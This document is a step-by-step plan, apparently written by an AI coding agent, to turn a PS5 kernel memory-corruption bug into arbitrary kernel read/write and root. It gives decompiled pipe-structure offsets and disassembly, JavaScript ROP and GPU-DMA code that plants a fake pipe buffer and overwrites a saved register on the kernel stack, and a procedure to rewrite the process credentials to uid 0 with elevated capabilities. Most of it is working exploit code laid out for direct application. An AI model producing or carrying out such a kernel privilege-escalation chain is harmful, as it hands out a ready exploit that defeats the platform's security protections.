# FloodWrite → arb-R/W → root: EXACT implementation plan

**Verdict:** FloodWrite is scaffolded and every primitive field is now verified against
`14.22/kernel.elf`. Four edits turn it into a **survival-safe** arbitrary kernel R/W and
root. No clean-resume, no ROP on the woken thread, no IF=0 window: the flood-landed thread
does an ordinary `pipe_read`/`pipe_write` and returns to userland. All addresses below are
static VAs; running VA = static + `SLIDE`.

Scope: probe `galberik-userland/document/en/ps5/src/poc/dce_cap62.js`, native `src/native/call.js`
(imperative `native_call`), `src/native/rop.js` (`build_call_sequence` fd-forward), `src/core.js`
(`SYSCALL`, `native_syscall`). Per CLAUDE.md everything is dumped from the console; this plan is
static-only — the parent drives the console and applies the edits.

---

## 0. Ground truth: `struct pipe` layout (DECOMPILED, not assumed)

Recovered from `pipe_read` @ `0xffffffff80a10250` and `pipe_write` @ `0xffffffff80a10b24`.
`rbx` = `rpipe`/`wpipe` across both (the `_sleep` pushed-rbx; restored by `pop rbx` in the
`_sleep` epilogue — the FloodWrite controlling cell).

| off  | field    | type | read use (pipe_read)                         | write use (pipe_write)                      |
|------|----------|------|----------------------------------------------|---------------------------------------------|
|+0x00 | `cnt`    | u32  | `mov eax,[rbx]`; `jz`→sleep if 0; = bytes avail| bytes present (space = size−cnt)           |
|+0x04 | `in`     | u32  | zeroed on full drain                          | **write offset**: `mov edi,[rbx+0x04]`       |
|+0x08 | `out`    | u32  | **read offset**: `mov edi,[rbx+0x08]`         | —                                           |
|+0x0c | `size`   | u32  | `mov ecx,[rbx+0x0c]; sub ecx,out`             | space bound (`sub r14d,[rbx+0x04]`)          |
|+0x10 | `buffer` | u64  | **src** `add rdi,[rbx+0x10]` → `buffer+out`   | **dst** `add rdi,[rbx+0x10]` → `buffer+in`   |
|+0xe8 | `pipe_mtxp`| u64| `mov rdi,[rbx+0xe8]; add 0x228;` unlock/lock  | lock via saved `[rbp-0x30]` (NOT `[rbx+0xe8]`)|
|+0xf0 | flags    | u32  | PIPE_DIRECTW=0x400 (cnt==0 branch only)       | —                                           |

### pipe_read copyout proof (the arb-READ sink), one iteration @ 0x80a103c8:
```
0xffffffff80a103c8  mov  eax,[rbx]          ; cnt       (jnz → copyout path, bypasses EOF)
0xffffffff80a103d2  mov  ecx,[rbx+0x0c]     ; size
0xffffffff80a103d5  sub  ecx,[rbx+0x08]     ; size-out  (contiguous run)
0xffffffff80a103d8  mov  rdi,[rbx+0xe8]     ; pipe_mtxp
0xffffffff80a103e4  cmovnb ecx,eax          ; ecx = min(size-out, cnt)
0xffffffff80a103ed  cmovl  r13,r15          ; r13 = min(uio_resid, ecx)   = transfer len
0xffffffff80a103f1  mov  r15d,0x228; add rdi,r15; call 0x806cfe70   ; PIPE_UNLOCK(mtxp)
0xffffffff80a10405  mov  edi,[rbx+0x08]      ; out
0xffffffff80a10408  add  rdi,[rbx+0x10]      ; + buffer  => kernel SRC = buffer+out
0xffffffff80a10410  mov  esi,r13d            ; len
0xffffffff80a10413  call 0x809916b0          ; uiomove(SRC, len, uio) -> copyout to user rdbuf
0xffffffff80a10418  mov  rdi,[rbx+0xe8]; add 0x228; call 0x806cf8d0  ; PIPE_LOCK(mtxp)
```
=> With `cnt=0x40, out=0, size=0x4000, buffer=K`, one wake copies **0x40 bytes from kernel K**
into the reader's userland `rdbuf`. **`pipe_mtxp` (+0xe8) MUST be the live pipe's real mutex**
(the thread holds it on wake; unlock/lock @ +0x228 must balance) → reuse the mtx the locator
reads from the frame.

### pipe_write copyin proof (the arb-WRITE sink) @ 0x80a10b24:
```
0xffffffff80a10b08  sub  r14d,[rbx+0x04]     ; space uses in(+0x04)
0xffffffff80a10b24  mov  edi,[rbx+0x04]      ; in
0xffffffff80a10b27  add  rdi,[rbx+0x10]      ; + buffer => kernel DST = buffer+in
0xffffffff80a10b2b  mov  esi,r12d            ; len = min(uio_resid, space)
0xffffffff80a10b31  call 0x809916b0          ; uiomove(DST, len, uio) -> copyin from user
```
The write-path mutex is taken from a saved stack local `[rbp-0x30]` (the real wpipe/pipepair),
**not** from the corrupted `[rbx+0xe8]` → corrupting `rbx` does NOT desync the write lock
(self-safe). With `in=0, cnt=0, size=0x4000, buffer=K_dst`, one wake copies **user bytes to
kernel K_dst**.

---

## STEP 1 — FD BUG FIX (poc_run2 `if (PCBWRITE)` branch, lines 604–618)

**Bug:** lines 614 and 616 issue `sc(SYSCALL.ioctl, [0, 0xc0108102, mkib(...)])` against
**literal fd 0** (stdin) — no `open('/dev/gc')`, no fd-forward. The gc submit ioctl on fd 0
returns `ENOTTY`/`EBADF`; **no DMA runs**. Identical to the WRITEPATH bug already fixed. The
correct pattern is the shared FIRE tail at line 704.

**Exact replacement for lines 612–617** (`const c = []` … `return c;`):
```js
    const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
    const iocW = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib(CMDW)]);   // fd 0 = placeholder; forward patches arg0
    const iocR = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib(CMD)]);
    const c = [];
    c.push(st(WBUF + 0x00n, 0xcafebabedeadbeefn));                              // sentinel source
    c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocW, arg: 0 }, { to: iocR, arg: 0 }] }));
    c.push(iocW);                                                              // GPU-write WBUF -> P+0x1000
    c.push(st(TSBUF + 0x00n, 0n)); c.push(st(TSBUF + 0x08n, 60000000n)); c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));
    c.push(iocR);                                                              // re-read P -> DST (post-write)
    return c;
```
`forward` (rop.js) stores the `open` rax (the gc fd) into the **arg0 immediate** of both `iocW`
and `iocR` at runtime. This edit alone makes the existing PCBWRITE **sentinel** write land, which
validates the GPU-write lane before the real corruption below.

---

## STEP 2 — BATCH2: the two GPU-writes (plant fake pipe_buffer + corrupt rpipe)

Replace the sentinel pair above with the real plant. Both writes go to the **GPU-mapped alias
`P`** of the reclaimed kstack frame (`LATEGPUW` already flipped `P` GPU_W in BATCH1 @ line 408).
DMA to `P+X` lands on kstack offset `X`; the kernel sees that memory at `pageBase+X`.

### 2.0 Inputs from locator B (self-contained; do NOT depend on poc_main stash order)
Factor locator B (dce_cap62.js lines 979–1016) into a helper and call it at the top of the
non-PCBWRITE-sentinel BATCH2 so the values come from **this** reclaim's `DST`:
```js
function locate_pipe_frame() {                       // reads global DST (just GPU-read by BATCH1)
  const d = Number(DST);
  const bb = (o) => (BigInt(u32(read32(d+o+4)))<<32n) | BigInt(u32(read32(d+o)));
  const heap = (p)=>(p>>48n)===0xffffn && ((p>>40n)&0xffn)>=0x80n && ((p>>40n)&0xffn)<=0x9fn;
  const FLAGS = 0x0000104c00000000n; let Foff=-1, rpipe=0n;
  for (let o=0; o+0x28<=DMALEN; o+=8) {               // FLAGS cell; rpipe at F+0x20; [F+8]==[F+0x20]
    if (bb(o)===FLAGS) { const rp=bb(o+0x20); if (heap(rp) && bb(o+0x08)===rp) { Foff=o; rpipe=rp; break; } }
  }
  // pageBase: consensus >=3-link monotone rbp-chain (copy lines 991–1014 verbatim)
  const pageBase = /* consensus pb */ 0n;
  const mtx = Foff>=0 ? bb(Foff-0x10) : 0n;           // [rpipe+0xe8] live PIPE_MTX (F-0x10 = 0x3678)
  return { Foff, rpipe, pageBase, mtx };
}
```
Then: `const { Foff, pageBase, mtx } = locate_pipe_frame();`
`const fakeKVA = (pageBase + 0x1000n) & M;`  (M = `0xffffffffffffffffn`)
Guard: `if (Foff < 0 || pageBase === 0n || mtx === 0n) return [];`  (NOFRAME → no plant, no panic).

### 2.1 WRITE A — plant the fake pipe_buffer at `fakeKVA` (kstack offset 0x1000, below sleep rsp)
Build the fake `struct pipe` in `WBUF` (GPU_R source), then DMA `WBUF → P+0x1000`, len `0xf0`:
```js
const K = (0xffffffff80a10250n + SLIDE) & M;     // STEP-3 proof target = pipe_read (.text)
// zero WBUF[0..0xf0] first (WBUF persists from BATCH1):
for (let o=0; o<0xf0; o+=8) c.push(st(WBUF + BigInt(o), 0n));
c.push(st(WBUF + 0x00n, 0x40n));                 // cnt=0x40 (bytes to read)  | in=0
c.push(st(WBUF + 0x08n, 0x400000000000n));       // out=0 | size=0x4000  ((0x4000<<32)|0)
c.push(st(WBUF + 0x10n, K));                      // buffer = kernel SRC
c.push(st(WBUF + 0xe8n, mtx));                    // pipe_mtxp = live PIPE_MTX  (MANDATORY)
// plant packet in CMDW  (header/dmah: pm4 DMA_DATA, identical to BATCH1 line 192):
const header = BigInt(pm4_type3_header(0x50, 6)), dmah = BigInt(dma_data_header());
c.push(st(CMDW + 0x00n, (dmah << 32n) | header));
c.push(st(CMDW + 0x08n, WBUF));                   // src
c.push(st(CMDW + 0x10n, P + 0x1000n));            // dst = frame+0x1000 (GPU alias)
c.push(st(CMDW + 0x18n, 0xf0n));                  // len (covers +0xe8 qword)
```

### 2.2 WRITE B — corrupt `frame[0x36a8]` (saved rbx = rpipe) ← `fakeKVA`
Source = a single qword in `WBUF+0x200` (inside the GPU_R WBUF map); dst = `P+(Foff+0x20)` =
`P+0x36a8`; len 8:
```js
c.push(st(WBUF + 0x200n, fakeKVA));               // the value we write into the rpipe cell
c.push(st(CMDW2 + 0x00n, (dmah << 32n) | header));
c.push(st(CMDW2 + 0x08n, WBUF + 0x200n));         // src
c.push(st(CMDW2 + 0x10n, (P + BigInt(Foff + 0x20)) & M));  // dst = frame[0x36a8]
c.push(st(CMDW2 + 0x18n, 8n));
```

### 2.3 Submit both (open gc once, forward into BOTH), then GPU-settle
```js
const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
const iocA = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib(CMDW)]);     // plant
const iocB = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib(CMDW2)]);    // corrupt
c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocA, arg: 0 }, { to: iocB, arg: 0 }] }));
c.push(iocA);   // plant fake buffer FIRST (so the rpipe it points to is valid when corruption lands)
c.push(iocB);   // then corrupt rpipe
c.push(st(TSBUF + 0x00n, 0n)); c.push(st(TSBUF + 0x08n, 100000000n)); c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));  // 100ms: both DMAs retire before wake
```
**Ordering rule:** plant (iocA) must be submitted/settled before the wake; iocB before the wake.
The GPU doorbell is async, hence the 100ms settle (same constant the FIRE tail uses, line 712).

---

## STEP 3 — WAKE + READBACK (prove arb-READ beyond the GPU lane)

Wake the parked reader via **EOF** (close the write end). All 128 readers sleep on the same real
pipe channel; `close(wfd)` wakes all. The 127 uncorrupted readers re-read their real `rbx`
(`cnt==0` + EOF) → `read()` returns 0 and they re-park via `select(0,…)` (no `rdbuf` write). The
ONE corrupted reader re-reads `rbx=fakeKVA` → `cnt=0x40 ≠ 0` → takes the copyout branch
**before** any EOF check → copies 0x40 bytes from `K` into its userland `rdbuf`.

### 3.0 Prereq edits (park → fixed readback buffer)
- Add `const RDBUF = 0x600c00000n;` (next free after RTREPLY 0x600b00000) and mmap it in the
  BATCH1 mmap block (plain `PROT_RW`, no GPU): `c.push(sc(SYSCALL.mmap, [RDBUF, 0x4000, PROT_RW, MAP_ANON|MAP_PRIVATE|MAP_FIXED, -1, 0]));`
- In the PCBLAND park (line 338) change `const rdbuf = park + 0x340;` → `const rdbuf = Number(RDBUF);`
  so BATCH2/poc_main can read the landed bytes from a known address. (Child `read(rfd, RDBUF, 0x100)`.)

### 3.1 Wake + readback (imperative `native_syscall`; close is a single call)
Append to the BATCH2 `c` plan (runs in the same ROP batch as the plant):
```js
const rfd = read32(Number(RFD)), wfd = rfd + 1;   // real pipe fds (RFD stashed by the park groom)
c.push(sc(SYSCALL.close, [wfd]));                  // EOF-wake all readers
c.push(st(TSBUF + 0x00n, 0n)); c.push(st(TSBUF + 0x08n, 50000000n)); c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));  // 50ms: woken reader copyouts
return c;   // boot.js fires the batch with ONE trigger
```
Then in **poc_main** (plain JS, next pass) verify the readback — this is the arb-read proof:
```js
const got = (BigInt(u32(read32(Number(RDBUF)+4)))<<32n) | BigInt(u32(read32(Number(RDBUF))));
const want = 0x56415741e5894855n;                 // pipe_read prologue qword (slide-independent content)
beacon('FLOODR', 'rdbuf=0x'+got.toString(16)+' want=0x'+want.toString(16)+(got===want?' ARB-READ OK':' MISS'));
```
`0x56415741e5894855` = `55 48 89 e5 41 57 41 56` = `push rbp; mov rbp,rsp; push r15; push r14`
(verified `p8 @ 0xffffffff80a10250`). The code bytes are identical at any slide, so a match proves
we read kernel `.text` through the fake pipe — **not** through the GPU DMA lane (the lane only
reaches `P`; `K` is on a different page). Equivalent to proving arbitrary read of any kernel addr.

Alternatively, if `native_call` is used imperatively from `poc_main` (per the validated 3-pass
capture), the whole wake can be issued directly:
```js
native_syscall(SYSCALL.close, [wfd]);             // wake
native_syscall(SYSCALL.nanosleep, [tsbuf, 0]);    // settle
// read RDBUF as above
```

---

## STEP 4 — ROOT (arbitrary kernel WRITE via a pipe_write-parked thread → ucred)

The write primitive is the mirror of Step 3 against `pipe_write`. Once arb-R/W is proven, root is
a read-modify-write of the shared `ucred` (all WebProcess threads share `proc->p_ucred`).

### 4.1 Recover `ucred` KVA (arb-READ)
- Get the landed thread's `struct thread *td` from the recon frame. `td` is a saved register in
  the `cpu_switch` frame already surfaced by locator B's rbp-chain (the CleanResume path used
  `r15=TD`). From `DST` read the TD slot the KVERIFY beacon reports (`Sva`-relative), or walk:
  pick any frame cell that is a kstack KVA and whose `+0x8` deref (via Step-3 read) yields a sane
  `proc`.
- `ucred = read64(TD + 0x140)` using the Step-3 read primitive (fake read-pipe `buffer=TD+0x140`,
  `cnt=8`, wake, read `RDBUF`). Sanity-gate before writing:
  `cr_ref=read64(ucred+0x00)` small/positive; `cr_uid=read32(ucred+0x04)` = WebProcess uid.

### 4.2 Read the ucred block, patch in userland (zzb-ucred-recipe.md / Cap62RootBody)
Read `0x68` bytes at `ucred+0x00` into `RDBUF` (fake read-pipe `buffer=ucred, cnt=0x68`). Patch a
userland scratch copy of bytes `[0x04 .. 0x68)`:
| field       | ucred off | new value                  | note                      |
|-------------|-----------|----------------------------|---------------------------|
| `cr_uid`    | +0x04     | `0`                        | plain                     |
| `cr_ruid`   | +0x08     | `0`                        | plain                     |
| `cr_authid` | +0x58     | `0x480100000000002c`       | plain qword               |
| `cap62`     | +0x60     | `read64(ucred+0x60) | (1<<62)` | **RMW** (preserve bits) |
Leave `cr_ref` (+0x00) and all other read bytes untouched by copying them through.

### 4.3 Flood a pipe_write-parked thread, point its wpipe at `ucred+0x04`, wake → copyin
- **Park variant:** add a `pipe_write` park ROP (mirror of the PCBLAND read park, line 333): the
  child `write(wfd2, src, n)` on a **pre-filled (full)** second pipe so it blocks in `pipe_write`
  (`cnt==size`, no room). `src` = the patched `[0x04..0x68)` block in a fixed user buffer; `n=0x64`.
- **Locate wpipe cell:** rerun `locate_pipe_frame()` tuned to pipe_write's `_sleep` priority-flags
  qword (the write-path `msleep` flags differ from read's `0x0000104c…`; read the live value off a
  known-good write-park frame once, same self-validating `[F+8]==[F+0x20]` test). `wpipe` cell is
  the write-path pushed-rbx.
- **Fake wpipe** at `fakeKVA2 = pageBase2+0x1000`: `cnt=0, in=0, out=0, size=0x4000,
  buffer=(ucred+0x04), +0xe8=live wMTX` (ignored by the write lock, set for parity). GPU-write it
  (WRITE A) and corrupt the wpipe cell ← `fakeKVA2` (WRITE B), exactly as Step 2.
- **Wake the writer:** drain the real pipe so the full-blocked writer gets room —
  `native_syscall(SYSCALL.read, [rfd2, scratch, 0x4000])` (or `close(rfd2)` → the writer wakes;
  with `cnt=0 size=0x4000` it has room and copyins before any EPIPE). On wake it re-reads
  `rbx=fakeKVA2` → `uiomove(ucred+0x04, 0x64, uio)` copies the patched block into `ucred`.
  The write lock uses the real saved wpipe (`[rbp-0x30]`) so the thread unwinds and returns to
  userland cleanly (survival-safe, same as the reader).

### 4.4 Verify root
```js
native_syscall(SYSCALL.setuid, [0]);              // now permitted (cap62 + uid path)
const uid = native_syscall(SYSCALL.getuid, []);   // imperative, returns rax
beacon('ROOT', 'getuid=' + uid + (uid === 0 ? ' ROOTED' : ' NOT-ROOT'));
```
Optionally confirm via arb-READ: `read32(ucred+0x04) === 0` and `(read64(ucred+0x60)>>62n)&1n === 1n`.

---

## Caveats / slide dependencies
- Every kernel VA used (`K`, `mtx`, `pageBase`, `ucred`, gadget-free — none here) is slide-relative;
  `SLIDE` is the per-boot F12 leak already banked in `localStorage`. The `pipe_read` proof constant
  `0x56415741e5894855` is slide-independent **content** read at `0x80a10250+SLIDE`.
- `pipe_mtxp` (+0xe8) in the READ fake MUST be the live mutex read from `frame[Foff-0x10]`; a wrong
  value unbalances `mtx_unlock/lock(+0x228)` → panic. The WRITE fake's +0xe8 is not consulted for
  locking (write path uses `[rbp-0x30]`), so the write is tolerant there.
- `cnt ≠ 0` is what makes the reader copyout **before** the EOF check — do not set `cnt=0` in the
  read fake or `close(wfd)` returns EOF(0) with no copyout (safe, but no read).
- NOFRAME guard (`Foff<0 || pageBase==0 || mtx==0 → return []`) keeps a missed reclaim panic-free:
  no open/plant/corrupt/wake happens, page tables stay intact.
- `td` recovery (Step 4.1) is the one offset still worth a one-shot on-console confirm (read
  `TD+0x8` → sane `proc`); everything else is decompile-verified.

## Next step (single most decisive)
Apply STEP 1 (fd fix) and run the existing PCBWRITE **sentinel** once: a `DST[0x1000] ==
0xcafebabedeadbeef` readback proves the GPU-write lane end-to-end. That single result unblocks
STEPS 2–4, which are mechanical from there.
